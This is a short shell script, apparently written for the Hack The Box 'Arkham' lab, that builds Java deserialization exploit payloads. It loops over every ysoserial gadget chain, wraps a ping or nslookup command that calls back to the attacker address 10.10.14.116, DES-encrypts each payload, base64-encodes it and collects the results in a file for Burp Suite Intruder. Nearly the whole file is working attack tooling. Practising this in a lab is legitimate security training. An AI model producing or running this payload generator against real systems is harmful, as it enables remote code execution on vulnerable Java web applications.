#!/bin/sh

# This script will generate base64 encode encrypted ysoserial valid payloads for arkham@hackthebox.eu
# and save them in a burp suite friendly txt file.
# this txt file called payload.txt, can be used in burp suite intruder functionality to send all the payloads
# one by one

# 1 : java -jar ysoserial.jar Myfaces1 'ping -n 1 10.10.14.116' > ping.dec.bin
# 2 : ../desCrypt.py -e -i ./ping.dec.bin  -o ping.enc.bin
# 3 : base64 -w0 ping.enc.bin

# a list of the payloads used by ysoserial.jar
payloads=$(java -jar ./ysoserial.jar 2>&1 | tail -n 32 | awk '{print $1}')

# generate various unencrypted ysoserial payloads
for payload in $payloads;do
	java -jar ysoserial.jar $payload "nslookup $payload.hackthebox.eu 10.10.14.116" > dec/ping_$payload.bin
	find dec/ -empty -delete
	# encrypt the unencrypted payload
	../desCrypt.py -e -i dec/ping_$payload.bin  -o enc/ping_$payload.enc.bin
done

rm payload.txt

for filename in $(ls enc);do
	echo $filename
	echo "$(base64 -w0 enc/$filename)" >> payload.txt
done
